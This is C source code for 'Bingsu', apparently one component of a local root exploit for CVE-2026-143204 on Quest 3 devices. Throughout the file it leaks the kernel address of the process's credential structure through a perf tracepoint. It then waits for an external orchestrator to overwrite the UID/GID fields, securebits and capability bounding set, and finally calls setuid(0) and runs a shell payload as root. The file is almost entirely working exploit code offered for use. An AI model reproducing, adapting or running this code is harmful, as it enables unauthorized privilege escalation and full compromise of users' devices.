/*
 * Bingsu — full-credential holder for CVE-2026-143204 on Quest 3.
 *
 * Leaks this process's live cred through the kmem_cache_alloc perf
 * tracepoint (setuid(getuid()) -> prepare_creds), keeps the process
 * alive, and waits for the orchestrator to subtract the target values
 * from every 32-bit ID field:
 *
 *   cred+4  uid     cred+8  gid
 *   cred+12 suid    cred+16 sgid
 *   cred+20 euid    cred+24 egid
 *   cred+28 fsuid   cred+32 fsgid
 *
 * When /data/local/tmp/bingsu_go appears and /proc/self/status shows
 * all eight IDs as zero, it calls setuid(0)/setgid(0), verifies again,
 * and execs /system/bin/id.  If anything is still nonzero it prints
 * BINGSU_ROOT_PARTIAL and keeps waiting so missing fields can be fixed
 * on the same cred without re-leaking.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef PERF_EVENT_IOC_ENABLE
#define PERF_EVENT_IOC_ENABLE _IO('$', 0)
#define PERF_EVENT_IOC_DISABLE _IO('$', 1)
#define PERF_EVENT_IOC_RESET _IO('$', 3)
#endif

#ifndef __NR_perf_event_open
#define __NR_perf_event_open 241
#endif

#define BINGSU_CODENAME "Bingsu"
#define BINGSU_SECFILE "/data/local/tmp/bingsu_securebits"

static int marker_announced;
static int fast_warned;
static int last_securebits = -1;

static long perf_open(struct perf_event_attr *a, pid_t pid, int cpu,
		      int group, unsigned long flags)
{
	return syscall(__NR_perf_event_open, a, pid, cpu, group, flags);
}

static uint32_t rd32(const void *p)
{
	uint32_t v;
	memcpy(&v, p, 4);
	return v;
}

static uint64_t rd64(const void *p)
{
	uint64_t v;
	memcpy(&v, p, 8);
	return v;
}

static int scan_one(unsigned int id, uint64_t *cred_ptr, uint64_t *cred_site)
{
	const int page = 4096;
	const int data_pages = 8;
	struct perf_event_attr attr;
	struct perf_event_mmap_page *meta;
	unsigned char *ring, *data;
	uint64_t head, tail;
	uint32_t mask;
	long fd;
	int found = 0;

	memset(&attr, 0, sizeof(attr));
	attr.type = PERF_TYPE_TRACEPOINT;
	attr.size = sizeof(attr);
	attr.config = id;
	attr.sample_period = 1;
	attr.sample_type = PERF_SAMPLE_RAW;
	attr.disabled = 1;
	attr.wakeup_events = 1;
	attr.exclude_hv = 1;
	fd = perf_open(&attr, 0, -1, -1, 0);
	if (fd < 0)
		return -errno;
	ring = mmap(NULL, (size_t)(data_pages + 1) * page,
		    PROT_READ | PROT_WRITE, MAP_SHARED, (int)fd, 0);
	if (ring == MAP_FAILED) {
		int e = errno;
		close((int)fd);
		return -e;
	}
	meta = (struct perf_event_mmap_page *)ring;
	ioctl((int)fd, PERF_EVENT_IOC_RESET, 0);
	ioctl((int)fd, PERF_EVENT_IOC_ENABLE, 0);
	/* Three identical calls: at least one cred_jar alloc each time.
	 * The last matching event is the cred installed by the last call.
	 */
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	ioctl((int)fd, PERF_EVENT_IOC_DISABLE, 0);
	__sync_synchronize();
	head = meta->data_head;
	tail = meta->data_tail;
	mask = (uint32_t)meta->data_size - 1;
	data = ring + meta->data_offset;
	while (tail < head) {
		struct perf_event_header hdr;
		uint32_t off = (uint32_t)tail & mask;
		unsigned int i;

		for (i = 0; i < sizeof(hdr); i++)
			((unsigned char *)&hdr)[i] = data[(off + i) & mask];
		if (hdr.size < sizeof(hdr) || hdr.size > page) {
			tail += 8;
			continue;
		}
		if (hdr.type == PERF_RECORD_SAMPLE && hdr.size >= 12) {
			unsigned char rec[1024];
			uint32_t raw_size;

			if (hdr.size <= sizeof(rec)) {
				for (i = 0; i < hdr.size; i++)
					rec[i] = data[(off + i) & mask];
				raw_size = rd32(rec + 8);
				if (raw_size >= 44 && 12 + raw_size <= hdr.size) {
					const unsigned char *raw = rec + 12;
					uint64_t req = rd64(raw + 24);
					uint64_t alloc = rd64(raw + 32);
					if (req == 0xa8ULL && alloc == 0xc0ULL) {
						*cred_ptr = rd64(raw + 16);
						*cred_site = rd64(raw + 8);
						found = 1;
					}
				}
			}
		}
		tail += hdr.size;
	}
	meta->data_tail = head;
	munmap(ring, (size_t)(data_pages + 1) * page);
	close((int)fd);
	return found;
}

static int read_ids(int u[4], int g[4])
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];
	int got = 0;

	u[0] = u[1] = u[2] = u[3] = -1;
	g[0] = g[1] = g[2] = g[3] = -1;
	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "Uid:", 4)) {
			if (sscanf(line + 4, "%d %d %d %d",
				   &u[0], &u[1], &u[2], &u[3]) == 4)
				got |= 1;
		} else if (!strncmp(line, "Gid:", 4)) {
			if (sscanf(line + 4, "%d %d %d %d",
				   &g[0], &g[1], &g[2], &g[3]) == 4)
				got |= 2;
		}
	}
	fclose(f);
	return got == 3;
}

static void print_ids(const char *tag)
{
	int u[4], g[4];

	if (!read_ids(u, g)) {
		printf("%s STATUS_UNREADABLE\n", tag);
		return;
	}
	printf("%s uid=%d/%d/%d/%d gid=%d/%d/%d/%d\n", tag,
	       u[0], u[1], u[2], u[3], g[0], g[1], g[2], g[3]);
}

static int all_zero(void)
{
	int u[4], g[4], i;

	if (!read_ids(u, g))
		return 0;
	for (i = 0; i < 4; i++)
		if (u[i] != 0 || g[i] != 0)
			return 0;
	return 1;
}

/* Fast path: the orchestrator writes only euid (+20), securebits (+36) and
 * the low word of cap_bset (+64).  Real/saved IDs stay at the shell UID;
 * asuid 0 normalizes them after the privileged-root exec.  Releasing is
 * safe only when all three writes are visible: euid 0, securebits 0, and a
 * full bounding set.  The remaining IDs are deliberately not checked. */
static int cap_bnd_full(void)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];
	unsigned long long v;
	int full = 0;

	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "CapBnd: %llx", &v) == 1) {
			full = (v == 0xffffffffULL);
			break;
		}
	}
	fclose(f);
	return full;
}

static int fast_ready(void)
{
	int u[4], g[4];
	long sb;

	if (!read_ids(u, g))
		return 0;
	if (u[1] != 0)
		return 0;
	sb = prctl(PR_GET_SECUREBITS, 0, 0, 0, 0);
	if (sb != 0)
		return 0;
	return cap_bnd_full();
}

static void print_caps(const char *tag)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];

	if (!f) {
		printf("%s CAPS_UNREADABLE\n", tag);
		return;
	}
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "Cap", 3) ||
		    !strncmp(line, "NoNewPrivs", 10) ||
		    !strncmp(line, "Seccomp", 7)) {
			line[strcspn(line, "\n")] = 0;
			printf("%s %s\n", tag, line);
		}
	}
	fclose(f);
}

static void print_securebits(const char *tag)
{
	int sb = prctl(PR_GET_SECUREBITS, 0, 0, 0, 0);

	if (sb < 0)
		printf("%s SECUREBITS_ERR errno=%d\n", tag, errno);
	else
		printf("%s SECUREBITS=%d\n", tag, sb);
}

/* The orchestrator cannot see securebits in /proc/<pid>/status, and the
 * once-per-2s log line is too stale to decide whether a subtract landed.
 * Publish the live value on every change so the gate can stop before a
 * second subtract underflows the field. */
static void publish_securebits(void)
{
	int sb = prctl(PR_GET_SECUREBITS, 0, 0, 0, 0);
	char buf[32];
	int fd, n;

	if (sb == last_securebits)
		return;
	fd = open(BINGSU_SECFILE, O_WRONLY | O_CREAT | O_TRUNC, 0666);
	if (fd < 0)
		return;
	n = snprintf(buf, sizeof(buf), "%d\n", sb);
	if (n > 0)
		write(fd, buf, (size_t)n);
	close(fd);
	last_securebits = sb;
}

int main(int argc, char **argv)
{
	unsigned int id = 219;
	const char *marker = "/data/local/tmp/bingsu_go";
	const char *payload = NULL;
	uint64_t ptr = 0, site = 0;
	long rc;
	int i, r;
	int fast_mode = 0;

	if (argc > 1)
		id = (unsigned int)strtoul(argv[1], NULL, 0);
	if (argc > 2)
		marker = argv[2];
	if (argc > 3)
		payload = argv[3];
	if (argc > 4)
		fast_mode = !strcmp(argv[4], "fast");
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("%s hold pid=%d uid=%d euid=%d id=%u marker=%s payload=%s mode=%s\n",
	       BINGSU_CODENAME, (int)getpid(), (int)getuid(),
	       (int)geteuid(), id, marker, payload ? payload : "(id)",
	       fast_mode ? "fast" : "full");
	print_securebits("START");
	print_caps("START");
	publish_securebits();
	unlink(marker);
	r = scan_one(id, &ptr, &site);
	if (r != 1) {
		printf("BINGSU_LEAK_FAIL r=%d\n", r);
		return 1;
	}
	printf("BINGSU_CRED=0x%llx site=0x%llx pid=%d\n",
	       (unsigned long long)ptr, (unsigned long long)site, (int)getpid());
	print_ids("LEAK");
	printf("WAITING marker=%s timeout=3600s\n", marker);

	/* 36000 * 100ms = 3600s; print status every 2s. */
	for (i = 0; i < 36000; i++) {
		publish_securebits();
		if (access(marker, F_OK) == 0) {
			if (!marker_announced) {
				printf("MARKER seen\n");
				print_ids("PRE");
				print_caps("PRE");
				print_securebits("PRE");
				marker_announced = 1;
			}
			if (fast_mode) {
				if (!fast_ready()) {
					if (!fast_warned) {
						printf("BINGSU_FAST_PARTIAL waiting-for-euid-securebits-capbnd\n");
						fast_warned = 1;
					}
					usleep(100000);
					continue;
				}
				unlink(marker);
				marker_announced = 0;
				fast_warned = 0;
				printf("BINGSU_ROOT_OK\n");
				if (payload) {
					/* Go straight through asuid: /system/bin/sh
					 * drops euid to the real UID on startup, which
					 * would lose the privileged-root exec. */
					printf("EXEC asuid payload=%s\n", payload);
					execl("/data/local/tmp/asuid", "asuid", "0",
					      "/system/bin/sh", payload,
					      (char *)NULL);
					perror("execl asuid payload");
				} else {
					printf("EXEC asuid id\n");
					execl("/data/local/tmp/asuid", "asuid", "0",
					      "/system/bin/id", (char *)NULL);
					perror("execl asuid id");
				}
				return 4;
			}
			unlink(marker);
			marker_announced = 0;
			fast_warned = 0;
			if (!all_zero()) {
				printf("BINGSU_ROOT_PARTIAL waiting-for-more-writes\n");
				continue;
			}
			if (payload) {
				/* IDs already 0/0/0/0; skip set*id() so the
				 * credential (and any cap writes) is not
				 * replaced before the payload exec. */
				printf("SETUID0 skip-payload-already-0\n");
				printf("SETGID0 skip-payload-already-0\n");
			} else {
				errno = 0;
				rc = syscall(SYS_setuid, 0);
				printf("SETUID0 rc=%ld errno=%d\n", rc, errno);
				errno = 0;
				rc = syscall(SYS_setgid, 0);
				printf("SETGID0 rc=%ld errno=%d\n", rc, errno);
			}
			print_ids("POST");
			print_caps("POST");
			print_securebits("POST");
			if (!all_zero()) {
				printf("BINGSU_ROOT_PARTIAL after-setid\n");
				return 3;
			}
			printf("BINGSU_ROOT_OK\n");
			if (payload) {
				printf("EXEC payload=%s\n", payload);
				execl("/system/bin/sh", "sh", "-c", payload,
				      (char *)NULL);
				perror("execl payload");
			} else {
				execl("/system/bin/id", "id", NULL);
				perror("execl id");
			}
			return 4;
		} else {
			marker_announced = 0;
			fast_warned = 0;
		}
		if ((i % 20) == 19) {
			print_ids("WAIT");
			print_securebits("WAIT");
			print_caps("WAIT");
		}
		usleep(100000);
	}
	printf("BINGSU_TIMEOUT\n");
	print_ids("TIMEOUT");
	return 2;
}
